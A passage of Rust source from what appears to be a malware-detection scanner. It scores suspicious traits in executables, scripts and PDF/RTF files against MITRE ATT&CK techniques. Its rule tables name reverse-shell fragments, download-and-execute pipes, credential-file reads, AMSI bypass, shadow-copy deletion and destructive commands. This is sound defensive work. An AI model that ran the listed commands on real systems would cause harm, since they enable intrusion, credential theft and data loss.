        out.push(
            Finding::new("PE.TIMESTAMP.INVALID", "Implausible compile timestamp", 15, Category::Structural)
                .desc("The PE header has no valid compile time, which is typical of hand-built or tampered headers.")
                .evidence(format!("TimeDateStamp = 0x{:08x}", ts))
                .mitre(&["T1070.006"]),
        );
    } else if (ts as u64) > now + 86_400 * 2 {
        out.push(
            Finding::new("PE.TIMESTAMP.FUTURE", "Compile timestamp in the future", 20, Category::Structural)
                .desc("The PE header claims a compile time in the future, a sign of a forged or manipulated header.")
                .evidence(format!("TimeDateStamp = {}", crate::core::time::format_unix(ts as u64)))
                .mitre(&["T1070.006"]),
        );
    }

    // Entry point.
    if pe.entry_point != 0 && !pe.sections.is_empty() {
        match pe.entry_section {
            None => {
                out.push(
                    Finding::new("PE.ENTRY.OUTSIDE", "Entry point outside any section", 30, Category::Structural)
                        .desc("The entry point does not belong to any section, which is invalid for a normal executable.")
                        .evidence(format!("AddressOfEntryPoint = 0x{:x}", pe.entry_point))
                        .mitre(&["T1027.002"]),
                );
            }
            Some(i) => {
                let s = &pe.sections[i];
                if !s.is_executable() {
                    out.push(
                        Finding::new("PE.ENTRY.NONEXEC", "Entry point in a non-executable section", 25, Category::Structural)
                            .desc("Execution starts in a section that is not marked executable, which is unusual and often indicates packing or a manipulated header.")
                            .evidence(format!("entry 0x{:x} in '{}'", pe.entry_point, s.name))
                            .mitre(&["T1027.002"]),
                    );
                }
            }
        }
    }

    // Sections.
    let mut wx = Vec::new();
    let mut high_entropy = Vec::new();
    let mut unusual = Vec::new();
    for s in &pe.sections {
        if s.is_writable() && s.is_executable() {
            wx.push(s.name.clone());
        }
        if s.entropy > 7.2 && s.raw_size > 4096 {
            high_entropy.push(format!("{} ({:.2})", s.name, s.entropy));
        }
        let n = s.name.to_ascii_lowercase();
        if !n.is_empty() && !COMMON_SECTIONS.contains(&n.as_str()) && !n.starts_with('.') {
            unusual.push(s.name.clone());
        }
    }
    if !wx.is_empty() {
        out.push(
            Finding::new("PE.SECTION.WX", "Writable and executable section", 25, Category::Structural)
                .desc("A section is both writable and executable. Legitimate compilers rarely produce this; it is common in packed and self-modifying code.")
                .evidence(wx.join(", "))
                .mitre(&["T1055"]),
        );
    }
    if !high_entropy.is_empty() {
        out.push(
            Finding::new("PE.SECTION.ENTROPY", "High-entropy section", 20, Category::Packing)
                .desc("A section is close to random, which indicates compression, encryption or obfuscation.")
                .evidence(high_entropy.join(", "))
                .mitre(&["T1027.002"]),
        );
    }
    if !unusual.is_empty() {
        out.push(
            Finding::new("PE.SECTION.NAMES", "Unusual section names", 15, Category::Structural)
                .desc("The image has sections with non-standard names, sometimes used to hide code or data.")
                .evidence(unusual.join(", ")),
        );
    }
    if let Some(p) = &pe.info.packed {
        out.push(
            Finding::new("PE.PACKED", "Packed executable", 25, Category::Packing)
                .desc("The executable is packed, so its real code is hidden until run time. Malware is frequently packed to evade static analysis.")
                .evidence(p.clone())
                .mitre(&["T1027.002"]),
        );
    }
    if pe.sections.is_empty() {
        out.push(
            Finding::new("PE.SECTION.NONE", "PE image without sections", 30, Category::Structural)
                .desc("The image declares no sections at all, which no normal compiler produces."),
        );
    }

    // Imports.
    if !pe.has_clr && pe.import_count > 0 && pe.import_count < 3 && !pe.is_dll() {
        out.push(
            Finding::new("PE.IMPORTS.TINY", "Almost no imports", 20, Category::Packing)
                .desc("The executable imports almost nothing, so it must resolve its API calls at run time or is packed.")
                .evidence(format!("{} imported function(s)", pe.import_count))
                .mitre(&["T1027.002"]),
        );
    }
    if pe.imports.is_empty() && !pe.has_clr && !pe.is_dll() {
        out.push(
            Finding::new("PE.IMPORTS.NONE", "No import table", 25, Category::Structural)
                .desc("The executable has no import table at all.")
                .mitre(&["T1027.002"]),
        );
    }

    // Overlay.
    if pe.overlay_size > 0 {
        let off = pe.overlay_offset as usize;
        let embedded_pe = data.get(off..off + 2) == Some(b"MZ") && data.len() > off + 0x40 && {
            let e = u32::from_le_bytes([data[off + 0x3c], data[off + 0x3d], data[off + 0x3e], data[off + 0x3f]]) as usize;
            data.get(off + e..off + e + 4) == Some(b"PE\0\0")
        };
        if embedded_pe {
            out.push(
                Finding::new("PE.OVERLAY.PE", "Executable embedded in overlay", 40, Category::Structural)
                    .desc("A second PE image is appended to the file. This is how many droppers carry their payload.")
                    .evidence(format!("overlay at 0x{:x}, {} bytes", off, pe.overlay_size))
                    .mitre(&["T1027.009"]),
            );
        } else if pe.overlay_size > (1 << 20) && pe.overlay_size * 5 > data.len() as u64 {
            out.push(
                Finding::new("PE.OVERLAY.LARGE", "Large overlay", 15, Category::Structural)
                    .desc("A large amount of data is appended after the last section, which is often an encrypted configuration or payload.")
                    .evidence(format!("{} bytes at 0x{:x}", pe.overlay_size, off)),
            );
        }
    }

    // TLS callbacks run before the entry point.
    if pe.tls_callbacks > 0 {
        out.push(
            Finding::new("PE.TLS.CALLBACKS", "TLS callbacks present", 20, Category::Evasion)
                .desc("The image registers thread-local-storage callbacks, which execute before the program entry point and are sometimes used to defeat analysis.")
                .evidence(format!("{} callback(s)", pe.tls_callbacks))
                .mitre(&["T1055"]),
        );
    }

    // Debug path.
    if let Some(pdb) = &pe.pdb_path {
        let l = pdb.to_ascii_lowercase();
        if ["\\users\\", "\\desktop\\", "\\downloads\\", "\\appdata\\", "\\temp\\", "/home/", "/tmp/", "asyncrat", "quasar", "njrat", "remcos", "cobalt", "builder", "stub", "client"].iter().any(|m| l.contains(m)) {
            out.push(
                Finding::new("PE.DEBUG.PATH", "Suspicious debug path", 20, Category::Structural)
                    .desc("The PDB path left by the compiler points to a user directory or mentions a builder, stub or known RAT family.")
                    .evidence(pdb.clone()),
            );
        }
    }

    // Version information vs. file name.
    if let Some((_, original)) = pe.version_info.iter().find(|(k, _)| k == "OriginalFilename") {
        let orig = original.to_ascii_lowercase();
        if !orig.is_empty() && orig != name && name.ends_with(".exe") && orig.ends_with(".exe") {
            out.push(
                Finding::new("PE.VERSION.MISMATCH", "File name differs from version information", 20, Category::Masquerading)
                    .desc("The file's name does not match the original file name recorded in its version resource.")
                    .evidence(format!("file '{}', resource '{}'", name, orig))
                    .mitre(&["T1036.005"]),
            );
        }
    }

    // System binary outside System32 with no version information.
    if is_system_name && !in_trusted_system_dir(path) && pe.version_info.is_empty() && !pe.has_signature {
        out.push(
            Finding::new("PE.SYSTEM.FAKE", "Unsigned system binary without version information", 40, Category::Masquerading)
                .desc("The file pretends to be a Windows system binary but has neither a digital signature nor the version resources that genuine system files carry.")
                .evidence(name.clone())
                .mitre(&["T1036.005"]),
        );
    }

    // RCDATA resources with high entropy are often encrypted configuration.
    for r in pe.resources_of_type(10) {
        if let Some(d) = &r.data {
            if d.len() >= 64 && entropy::shannon(d) > 7.0 {
                out.push(
                    Finding::new("PE.RESOURCE.RCDATA", "Encrypted data in RCDATA resource", 15, Category::Config)
                        .desc("An RCDATA resource contains high-entropy data. RATs such as Remcos and AsyncRAT keep their encrypted configuration there.")
                        .evidence(format!("{} ({} bytes, entropy {:.2})", r.name, d.len(), entropy::shannon(d)))
                        .mitre(&["T1027"]),
                );
                break;
            }
        }
    }

    // .NET specifics.
    if let Some(dn) = dotnet {
        if pe.clr_flags & 1 != 0 && dn.methods.len() < 12 && !dn.manifest_resources.is_empty() {
            out.push(
                Finding::new("DOTNET.STUB", "Small managed stub with embedded resources", 20, Category::Structural)
                    .desc("The assembly has very few methods but carries embedded resources, the typical shape of a loader that decrypts its payload at run time.")
                    .evidence(format!("{} methods, {} resource(s)", dn.methods.len(), dn.manifest_resources.len())),
            );
        }
        let mut short = 0usize;
        for n in dn.type_defs.iter().chain(dn.methods.iter()) {
            let last = n.rsplit('.').next().unwrap_or(n);
            if last.len() <= 2 || (last.len() <= 6 && last.chars().any(|c| c.is_ascii_digit())) {
                short += 1;
            }
        }
        let total = dn.type_defs.len() + dn.methods.len();
        if total >= 10 && short * 10 >= total * 6 {
            out.push(
                Finding::new("DOTNET.OBFUSCATED", "Obfuscated managed names", 25, Category::Obfuscation)
                    .desc("Most type and method names are single letters or short random strings, which indicates an obfuscator.")
                    .evidence(format!("{} of {} names are meaningless", short, total))
                    .mitre(&["T1027"]),
            );
        }
        let suspicious_ns = ["protect", "obfus", "confus", "reactor", "smartassembly", "dotfuscator", "babel", "eaz", "agile"];
        if dn.assembly_refs.iter().any(|a| suspicious_ns.iter().any(|s| a.to_ascii_lowercase().contains(s))) {
            out.push(
                Finding::new("DOTNET.PROTECTOR", "Obfuscator or protector referenced", 25, Category::Obfuscation)
                    .desc("The assembly references a known .NET obfuscator or packer.")
                    .evidence(dn.assembly_refs.join(", "))
                    .mitre(&["T1027.002"]),
            );
        }
    }

    // Modern mitigations.
    if !pe.is_aslr() && !pe.is_nx() && !pe.has_clr && !pe.is_dll() {
        out.push(
            Finding::new("PE.MITIGATIONS.NONE", "No ASLR or DEP", 10, Category::Structural)
                .desc("The executable opts out of address space layout randomisation and data execution prevention, which current compilers enable by default."),
        );
    }
    out
}

// ---------------------------------------------------------------------------
// ELF / Mach-O / .NET
// ---------------------------------------------------------------------------

fn elf_findings(elf: &ElfFile) -> Vec<Finding> {
    let mut out = Vec::new();
    if let Some(i) = &elf.interpreter {
        if i.contains("/bin/sh") || i.contains("/bin/bash") || i.contains("busybox") || !i.starts_with('/') {
            out.push(
                Finding::new("ELF.INTERP", "Unusual ELF interpreter", 40, Category::Structural)
                    .desc("The dynamic loader path is not a normal system loader. A shell as interpreter means the file is really a script disguised as an executable.")
                    .evidence(i.clone())
                    .mitre(&["T1036"]),
            );
        }
    }
    if elf.is_static && elf.etype == 2 && elf.symbols.iter().any(|s| s == "socket" || s == "connect") {
        out.push(
            Finding::new("ELF.STATIC_NET", "Statically linked network binary", 20, Category::Structural)
                .desc("A statically linked executable with network functionality is unusual outside of containers and embedded systems.")
                .evidence(format!("{} symbols, {} needed libraries", elf.symbols.len(), elf.needed.len())),
        );
    }
    if elf.exported.iter().any(|e| e.starts_with("LD_PRELOAD") || e == "hijack" || e == "hook") {
        out.push(
            Finding::new("ELF.EXPORTS.HOOK", "Suspicious exported symbols", 25, Category::Evasion)
                .desc("The library exports symbols that suggest it hooks or hijacks other programs.")
                .evidence(elf.exported.join(", ")),
        );
    }
    out
}

fn macho_findings(m: &MachoFile) -> Vec<Finding> {
    let mut out = Vec::new();
    let odd: Vec<&String> = m
        .dylibs
        .iter()
        .filter(|d| !d.starts_with("/usr/lib/") && !d.starts_with("/System/") && !d.starts_with("/Library/Apple/") && !d.starts_with("@"))
        .collect();
    if !odd.is_empty() {
        out.push(
            Finding::new("MACHO.DYLIB.PATH", "Dylib loaded from a non-system path", 20, Category::Structural)
                .desc("The Mach-O image links against libraries outside the protected system locations.")
                .evidence(odd.iter().map(|s| s.as_str()).collect::<Vec<_>>().join(", "))
                .mitre(&["T1574.004"]),
        );
    }
    out
}

fn dotnet_findings(dn: &DotNetInfo) -> Vec<Finding> {
    let mut out = Vec::new();
    // P/Invoke declarations used for injection or keylogging.
    let pinvoke: Vec<&String> = dn
        .member_refs
        .iter()
        .filter(|m| {
            ["VirtualAlloc", "CreateThread", "WriteProcessMemory", "OpenProcess", "GetAsyncKeyState", "SetWindowsHookEx", "keybd_event", "ShowWindow", "LoadLibrary", "GetProcAddress"]
                .iter()
                .any(|p| m.eq_ignore_ascii_case(p))
        })
        .collect();
    if pinvoke.len() >= 2 {
        out.push(
            Finding::new("DOTNET.PINVOKE", "Managed code calling native APIs", 35, Category::Evasion)
                .desc("The managed assembly calls native Windows functions directly. This is how .NET RATs implement injection, keylogging and other techniques that the framework does not expose.")
                .evidence(pinvoke.iter().map(|s| s.as_str()).collect::<Vec<_>>().join(", "))
                .mitre(&["T1055", "T1056.001"]),
        );
    }
    let refs: Vec<&String> = dn
        .type_refs
        .iter()
        .filter(|t| {
            let l = t.to_ascii_lowercase();
            l.contains("system.net.sockets") || l.contains("system.net.webclient") || l.contains("system.net.http")
        })
        .collect();
    if !refs.is_empty() && dn.mentions_contains("Aes") {
        out.push(
            Finding::new("DOTNET.NET_CRYPTO", "Managed networking with encryption", 20, Category::Network)
                .desc("The assembly combines socket or HTTP classes with cryptographic primitives, the usual shape of a managed command-and-control client.")
                .evidence(refs.iter().map(|s| s.as_str()).collect::<Vec<_>>().join(", ")),
        );
    }
    out
}

// ---------------------------------------------------------------------------
// Scripts
// ---------------------------------------------------------------------------

struct ScriptRule {
    id: &'static str,
    title: &'static str,
    score: u32,
    category: Category,
    all: &'static [&'static str],
    any: &'static [&'static str],
    none: &'static [&'static str],
    langs: &'static [Lang],
    mitre: &'static [&'static str],
}

const fn sr(
    id: &'static str,
    title: &'static str,
    score: u32,
    category: Category,
    all: &'static [&'static str],
    any: &'static [&'static str],
    langs: &'static [Lang],
    mitre: &'static [&'static str],
) -> ScriptRule {
    ScriptRule { id, title, score, category, all, any, none: &[], langs, mitre }
}

const POWERSHELL: &[Lang] = &[Lang::PowerShell];
const VBS: &[Lang] = &[Lang::VbScript, Lang::JavaScript, Lang::Hta];
const BATCH: &[Lang] = &[Lang::Batch];
const SHELL: &[Lang] = &[Lang::Bash];
const PYTHON: &[Lang] = &[Lang::Python];
const PHP: &[Lang] = &[Lang::Php];

const SCRIPT_RULES: &[ScriptRule] = &[
    // PowerShell
    sr("PS.IEX", "Invoke-Expression usage", 25, Category::Script, &[], &["invoke-expression", "iex "], POWERSHELL, &["T1059.001"]),
    sr("PS.DOWNLOAD", "Remote content download", 30, Category::Script, &[], &["downloadstring", "downloaddata", "invoke-webrequest", "invoke-restmethod", "start-bitstransfer", "net.webclient", "webrequest::create"], POWERSHELL, &["T1105"]),
    sr("PS.ENCODED", "Base64 encoded content", 35, Category::Script, &[], &["-enc", "-encodedcommand", "frombase64string"], POWERSHELL, &["T1027"]),
    sr("PS.HIDDEN", "Hidden execution", 20, Category::Script, &["hidden"], &["-w", "-windowstyle", "start-process", "powershell"], POWERSHELL, &["T1564.003"]),
    sr("PS.EXECPOLICY", "Execution policy bypass", 30, Category::Script, &["executionpolicy"], &["bypass", "unrestricted"], POWERSHELL, &["T1059.001"]),
    sr("PS.AMSI", "AMSI bypass", 60, Category::Script, &[], &["amsiinitfailed", "amsiscanbuffer", "amsiutils", "amsicontext"], POWERSHELL, &["T1562.001"]),
    sr("PS.REFLECTION", "Reflection-based loading", 30, Category::Script, &[], &["reflection.assembly", "[system.reflection", "assembly::load", "getdelegatefortype"], POWERSHELL, &["T1620"]),
    sr("PS.SHELLCODE", "Shellcode runner", 60, Category::Script, &["virtualalloc"], &["createthread", "memcpy", "shellcode", "writeprocessmemory"], POWERSHELL, &["T1055"]),
    sr("PS.ADD_TYPE", "Inline P/Invoke compilation", 40, Category::Script, &["add-type"], &["dllimport", "pinvoke", "virtualalloc"], POWERSHELL, &["T1059.001"]),
    sr("PS.MIMIKATZ", "Credential dumping framework", 80, Category::Script, &[], &["sekurlsa", "invoke-mimikatz", "mimikatz", "lsadump"], POWERSHELL, &["T1003.001"]),
    sr("PS.DEFENDER_TAMPER", "Defender tampering", 55, Category::Script, &[], &["set-mppreference", "disablerealtimemonitoring", "add-mppreference -exclusionpath"], POWERSHELL, &["T1562.001"]),
    sr("PS.FRAMEWORK", "Offensive PowerShell framework", 60, Category::Script, &[], &["powersploit", "nishang", "invoke-shellcode", "invoke-kerberoast", "invoke-bloodhound", "powerview"], POWERSHELL, &["T1059.001"]),
    sr("PS.REVERSE", "Reverse TCP connection", 50, Category::Script, &["tcpclient"], &["reverse", "connect", "stream"], POWERSHELL, &["T1059.001", "T1071"]),
    sr("PS.CRED", "Credential handling", 35, Category::Script, &[], &["convertto-securestring", "get-credential", "lsass"], POWERSHELL, &["T1003"]),
    sr("PS.WMI", "WMI automation", 30, Category::Script, &["wmi"], &["win32_process", "create", "invoke"], POWERSHELL, &["T1047"]),
    sr("PS.SCHTASK", "Scheduled task registration", 30, Category::Script, &[], &["schtasks", "register-scheduledtask", "new-scheduledtask"], POWERSHELL, &["T1053.005"]),
    sr("PS.KEYLOG", "Keystroke capture", 50, Category::Script, &[], &["getasynckeystate", "setwindowshookex", "lowlevelkeyboardproc"], POWERSHELL, &["T1056.001"]),
    sr("PS.SCREEN", "Screen capture", 30, Category::Script, &[], &["copyfromscreen", "system.drawing.bitmap", "getbounds"], POWERSHELL, &["T1113"]),
    // VBScript / JScript / HTA
    sr("VBS.SHELL", "Script host object creation", 30, Category::Script, &["createobject"], &["wscript.shell", "scripting.filesystemobject", "shell.application"], VBS, &["T1059.005"]),
    sr("VBS.HTTP", "HTTP request object", 30, Category::Script, &[], &["msxml2", "serverxmlhttp", "xmlhttp", "winhttp", "microsoft.xmlhttp"], VBS, &["T1105"]),
    sr("VBS.POWERSHELL", "PowerShell launched from script", 30, Category::Script, &["powershell"], &[], VBS, &["T1059.001"]),
    sr("VBS.REG", "Registry autostart write", 40, Category::Script, &["regwrite"], &["\\run", "currentversion"], VBS, &["T1547.001"]),
    sr("VBS.HTA", "HTML application host", 25, Category::Script, &[], &["mshta", "activexobject", "hta:application"], VBS, &["T1218.005"]),
    sr("VBS.RUNDLL", "System binary proxy execution", 30, Category::Script, &[], &["rundll32", "regsvr32"], VBS, &["T1218"]),
    sr("VBS.FSO", "File system manipulation", 25, Category::Script, &["filesystemobject"], &["deletefile", "copyfile", "createfolder", "writetextfile", "createtextfile"], VBS, &["T1105"]),
    sr("VBS.KEYLOG", "Keystroke capture", 50, Category::Script, &[], &["getasynckeystate", "keylogger"], VBS, &["T1056.001"]),
    // Batch
    sr("BAT.CERTUTIL", "Certutil download", 40, Category::Script, &[], &["certutil"], BATCH, &["T1105", "T1218"]),
    sr("BAT.BITSADMIN", "Bitsadmin download", 40, Category::Script, &[], &["bitsadmin"], BATCH, &["T1105", "T1218"]),
    sr("BAT.POWERSHELL", "PowerShell launched from batch", 25, Category::Script, &[], &["powershell", "pwsh"], BATCH, &["T1059.001"]),
    sr("BAT.REG_RUN", "Run key persistence", 40, Category::Script, &["reg add"], &["\\run", "\\runonce", "currentversion\\run"], BATCH, &["T1547.001"]),
    sr("BAT.SCHTASKS", "Scheduled task creation", 40, Category::Script, &["schtasks"], &["/create", "/change"], BATCH, &["T1053.005"]),
    sr("BAT.VSS", "Shadow copy deletion", 75, Category::Script, &["vssadmin"], &["delete shadows"], BATCH, &["T1490"]),
    sr("BAT.USER", "Local user account change", 45, Category::Script, &["net user"], &["/add", "/delete"], BATCH, &["T1136.001"]),
    sr("BAT.FIREWALL", "Firewall disabled", 50, Category::Script, &["netsh", "off"], &[], BATCH, &["T1562.004"]),
    sr("BAT.LOGCLEAR", "Event log or journal cleared", 55, Category::Script, &[], &["wevtutil cl", "fsutil usn deletejournal"], BATCH, &["T1070.001"]),
    sr("BAT.WMIC", "WMIC process creation", 50, Category::Script, &["wmic"], &["process call create", "shadowcopy delete"], BATCH, &["T1047"]),
    sr("BAT.BCDEDIT", "Boot recovery disabled", 60, Category::Script, &["bcdedit"], &["recoveryenabled no", "bootstatuspolicy ignoreallfailures"], BATCH, &["T1490"]),
    // Shell
    // "sh -i" also matches "ssh -i", which every SSH wrapper contains.
    sr("SH.REVERSE", "Reverse shell", 60, Category::Script, &[], &["/dev/tcp/", "nc -e", "ncat -e", "socat exec", "bash -i", "mkfifo"], SHELL, &["T1059.004"]),
    sr("SH.CURL_EXEC", "Piped download and execute", 50, Category::Script, &["curl"], &["| sh", "|sh", "| bash", "|bash"], SHELL, &["T1059.004", "T1105"]),
    sr("SH.WGET_EXEC", "Piped download and execute", 50, Category::Script, &["wget"], &["| sh", "|sh", "| bash", "|bash"], SHELL, &["T1059.004", "T1105"]),
    sr("SH.CRONTAB", "Scheduled job persistence", 30, Category::Script, &[], &["crontab", "/etc/cron", "/etc/systemd/system", "systemctl enable"], SHELL, &["T1053.003"]),
    sr("SH.BASE64", "Base64 decoding", 35, Category::Script, &[], &["base64 -d", "base64 --decode"], SHELL, &["T1027"]),
    sr("SH.HISTORY", "Shell history cleared", 35, Category::Script, &[], &["history -c", "unset histfile", "rm ~/.bash_history"], SHELL, &["T1070.003"]),
    sr("SH.DESTRUCTIVE", "Destructive command", 60, Category::Script, &[], &["rm -rf /", "mkfs", "dd if=/dev/zero of=/dev/"], SHELL, &["T1485"]),
    sr(
        "SH.SSH",
        "SSH key or trust manipulation",
        30,
        Category::Script,
        &[],
        &[
            "stricthostkeychecking=no",
            ">> ~/.ssh/authorized_keys",
            ">> /root/.ssh/authorized_keys",
            ">> $home/.ssh/authorized_keys",
            ">> authorized_keys",
            "cat ~/.ssh/id_rsa",
            "cat /root/.ssh/id_rsa",
            "cat $home/.ssh/id_rsa",
            "cat .ssh/id_rsa",
        ],
        SHELL,
        &["T1552.004"],
    ),
    sr(
        "SH.PASSWD",
        "Account database access",
        30,
        Category::Script,
        &["/etc/"],
        &[
            "cat /etc/passwd",
            "cat /etc/shadow",
            "cat /etc/sudoers",
            "cat \"/etc/",
            "cat '/etc/",
            "cut -d: -f1 /etc/passwd",
            "awk -f: '/etc/passwd'",
        ],
        SHELL,
        &["T1003.008"],
    ),
    sr("SH.PRIVESC", "Privilege escalation attempt", 35, Category::Script, &[], &["chmod u+s", "chmod 777 /", "pkexec"], SHELL, &["T1548"]),
    // The file has to be appended to; merely mentioning it is normal.
    sr("SH.PERSIST", "Shell initialisation persistence", 30, Category::Script, &[">>"], &[".bashrc", ".profile", "/etc/rc.local", "ld.so.preload"], SHELL, &["T1546.004"]),
    sr("SH.LD_PRELOAD", "Dynamic linker preload", 45, Category::Script, &[], &["ld_preload"], SHELL, &["T1574.006"]),
    sr("SH.TOOLS", "Offensive tool invocation", 30, Category::Script, &[], &["nmap", "masscan", "hydra", "sqlmap", "john", "hashcat"], SHELL, &["T1046"]),
    // Python
    sr("PY.REVERSE", "Python reverse shell", 50, Category::Script, &["socket"], &["subprocess", "os.system", "pty.spawn", "os.dup2"], PYTHON, &["T1059.006"]),
    sr("PY.EVAL", "Dynamic code evaluation", 40, Category::Script, &["exec("], &["base64", "marshal.loads", "zlib.decompress", "codecs.decode"], PYTHON, &["T1027"]),
    sr("PY.EVAL_COMPILE", "Compiled code evaluation", 40, Category::Script, &["eval(compile"], &[], PYTHON, &["T1027"]),
    sr("PY.KEYLOG", "Keystroke capture", 45, Category::Script, &[], &["pynput", "keyboard.listener", "getasynckeystate"], PYTHON, &["T1056.001"]),
    sr("PY.SCREEN", "Screen capture", 30, Category::Script, &[], &["imagegrab", "import mss", "pyscreenshot"], PYTHON, &["T1113"]),
    sr("PY.DOWNLOAD_EXEC", "Download and execute", 50, Category::Script, &["requests.get"], &["exec", "eval", "subprocess"], PYTHON, &["T1105"]),
    sr("PY.DECODE", "Obfuscated payload decoding", 25, Category::Script, &[], &["base64.b64decode", "zlib.decompress", "codecs.decode"], PYTHON, &["T1027"]),
    // Web shells
    sr("PHP.WEBSHELL", "Web shell command execution", 45, Category::Script, &["<?php"], &["shell_exec", "passthru", "proc_open", "system(", "eval(", "assert("], PHP, &["T1505.003"]),
    sr("PHP.REMOTE", "Web shell driven by request parameters", 65, Category::Script, &["$_get"], &["eval", "system", "exec", "shell_exec", "passthru"], PHP, &["T1505.003"]),
    sr("PHP.SOCKET", "Outbound socket", 40, Category::Script, &[], &["fsockopen", "stream_socket_client"], PHP, &["T1071"]),
];

/// Decode script text, honouring UTF-8/UTF-16 byte order marks.
pub fn script_text(data: &[u8]) -> String {
    let data = &data[..data.len().min(8 << 20)];
    if data.starts_with(&[0xFF, 0xFE]) {
        let units: Vec<u16> = data[2..].chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect();
        return String::from_utf16_lossy(&units);
    }
    if data.starts_with(&[0xFE, 0xFF]) {
        let units: Vec<u16> = data[2..].chunks_exact(2).map(|c| u16::from_be_bytes([c[0], c[1]])).collect();
        return String::from_utf16_lossy(&units);
    }
    cstrings::bytes_to_text(data)
}

/// Script findings below this score are too generic for files that live in a
/// system directory, where legitimate administration scripts are the norm.
const TRUSTED_SCRIPT_SCORE: u32 = 55;

fn script_findings(lang: Lang, data: &[u8], trusted: bool) -> Vec<Finding> {
    let text = script_text(data);
    let lower = text.to_ascii_lowercase();
    let mut out = Vec::new();
    for r in SCRIPT_RULES {
        if !r.langs.is_empty() && !r.langs.contains(&lang) {
            continue;
        }
        if !r.all.iter().all(|p| lower.contains(p)) {
            continue;
        }
        if !r.any.is_empty() && !r.any.iter().any(|p| lower.contains(p)) {
            continue;
        }
        if r.none.iter().any(|p| lower.contains(p)) {
            continue;
        }
        let mut f = Finding::new(r.id, r.title, r.score, r.category)
            .desc("The script contains a pattern associated with malware delivery or remote control.")
            .mitre(r.mitre);
        for p in r.all.iter().chain(r.any.iter()).filter(|p| lower.contains(**p)).take(4) {
            f = f.evidence(format!("'{}'", p));
        }
        out.push(f);
    }

    // Download and execute: a script that fetches remote content and then
    // runs something is a dropper, whatever language it is written in.
    const DOWNLOADS: &[&str] = &[
        "downloadstring", "downloaddata", "downloadfile", "xmlhttp", "winhttp", "certutil", "bitsadmin", "wget ",
        "curl ", "invoke-webrequest", "start-bitstransfer",
    ];
    // The fetched content has to be handed to an interpreter or a script
    // host; a download and an unrelated command in the same file prove nothing.
    const EXECUTES: &[&str] = &[
        "iex ", "iex(", "invoke-expression", "wscript.shell", "shell.application", "start-process", "mshta", "rundll32",
        "regsvr32", "| sh", "|sh", "| bash", "|bash", "| python", "|python", "| perl", "|perl", "| iex", "|iex",
    ];
    let dl: Vec<&&str> = DOWNLOADS.iter().filter(|p| lower.contains(**p)).collect();
    let ex: Vec<&&str> = EXECUTES.iter().filter(|p| lower.contains(**p)).collect();
    if !dl.is_empty() && !ex.is_empty() {
        let mut f = Finding::new("SCRIPT.DROP_AND_RUN", "Script downloads and executes code", 100, Category::Script)
            .desc("The script fetches remote content and launches a command or program, which is how droppers deliver payloads.")
            .mitre(&["T1105", "T1059"]);
        for p in dl.iter().take(2).chain(ex.iter().take(2)) {
            f = f.evidence(format!("'{}'", p));
        }
        out.push(f);
    }

    // Obfuscation metrics.
    let backticks = lower.matches('`').count();
    let charcasts = lower.matches("[char]").count() + lower.matches("chr(").count() + lower.matches("char(").count();
    // "-f " is a flag of half the commands in /usr/bin, so it is not counted.
    let fmt = lower.matches("-f\"").count() + lower.matches("format(").count();
    let concat = lower.matches("+\"").count() + lower.matches("\"+").count();
    // Backticks are command substitution in shell, Perl and Ruby scripts,
    // where a large script uses dozens of them; elsewhere they are escapes.
    let backtick_limit = match lang {
        Lang::Bash | Lang::Perl | Lang::Ruby | Lang::Lua => usize::MAX,
        _ => 30,
    };
    if backticks > backtick_limit || charcasts > 8 || fmt > 40 || concat > 60 {
        out.push(
            Finding::new("SCRIPT.OBFUSCATED", "Obfuscated script", 20, Category::Obfuscation)
                .desc("The script uses character-by-character construction, format operators or escape characters to hide its real content.")
                .evidence(format!("{} backticks, {} char casts, {} format operators, {} concatenations", backticks, charcasts, fmt, concat))
                .mitre(&["T1027"]),
        );
    }
    let max_line = text.lines().map(|l| l.len()).max().unwrap_or(0);
    if max_line > 4000 {
        out.push(
            Finding::new("SCRIPT.LONG_LINE", "Extremely long line", 15, Category::Obfuscation)
                .desc("A very long line is typical of minified or machine-generated malicious scripts.")
                .evidence(format!("longest line: {} bytes", max_line)),
        );
    }
    if lower.contains("\\\\") && (lower.contains("ipc$") || lower.contains("\\tsclient") || lower.contains("\\admin$")) {
        out.push(
            Finding::new("SCRIPT.UNC", "Remote share access", 30, Category::Network)
                .desc("The script references administrative or terminal-services shares, used for lateral movement.")
                .mitre(&["T1021.002"]),
        );
    }
    // Base64 blobs that decode to something executable-looking.
    for (off, decoded) in cstrings::find_base64_blobs(data, 120, 8) {
        let d = String::from_utf8_lossy(&decoded).to_ascii_lowercase();
        if d.starts_with("mz")
            || ["powershell", "invoke-expression", "http://", "https://", "cmd.exe", "wscript", "createobject"]
                .iter()
                .any(|m| d.contains(m))
        {
            out.push(
                Finding::new("SCRIPT.BASE64_PAYLOAD", "Base64 encoded payload", 35, Category::Obfuscation)
                    .desc("The script carries a base64 blob that decodes to a command or an executable.")
                    .evidence(format!("{} decoded bytes at offset 0x{:x}", decoded.len(), off))
                    .mitre(&["T1027"]),
            );
            break;
        }
    }
    if trusted {
        out.retain(|f| f.score >= TRUSTED_SCRIPT_SCORE);
    }
    out
}

// ---------------------------------------------------------------------------
// Documents and blobs
// ---------------------------------------------------------------------------

fn document_findings(kind: FileKind, data: &[u8]) -> Vec<Finding> {
    let mut out = Vec::new();
    let lower: Vec<u8> = data.iter().take(4 << 20).map(|b| b.to_ascii_lowercase()).collect();
    let has = |p: &str| cstrings::find_bytes(&lower, p.as_bytes()).is_some();
    match kind {
        FileKind::Pdf => {
            let mut hits = Vec::new();
            for p in ["/javascript", "/js ", "/openaction", "/launch", "/embeddedfile", "/richmedia", "/objstm", "/aa ", "/uri"] {
                if has(p) {
                    hits.push(p.trim().to_string());
                }
            }
            if has("/javascript") && (has("/openaction") || has("/aa ") || has("/launch")) {
                out.push(
                    Finding::new("PDF.JAVASCRIPT", "PDF with automatic JavaScript", 60, Category::Script)
                        .desc("The PDF runs JavaScript automatically when opened, a common way to deliver malware or exploit the reader.")
                        .evidence(hits.join(", "))
                        .mitre(&["T1204.002"]),
                );
            } else if has("/embeddedfile") || has("/launch") {
                out.push(
                    Finding::new("PDF.EMBEDDED", "PDF with embedded or launched file", 40, Category::Script)
                        .desc("The PDF embeds or launches an external file.")
                        .evidence(hits.join(", "))
                        .mitre(&["T1204.002"]),
                );
            }
        }
        FileKind::Rtf => {
            if has("\\objdata") || has("\\objclass") {
                out.push(
                    Finding::new("RTF.OBJECT", "RTF with embedded OLE object", 50, Category::Script)
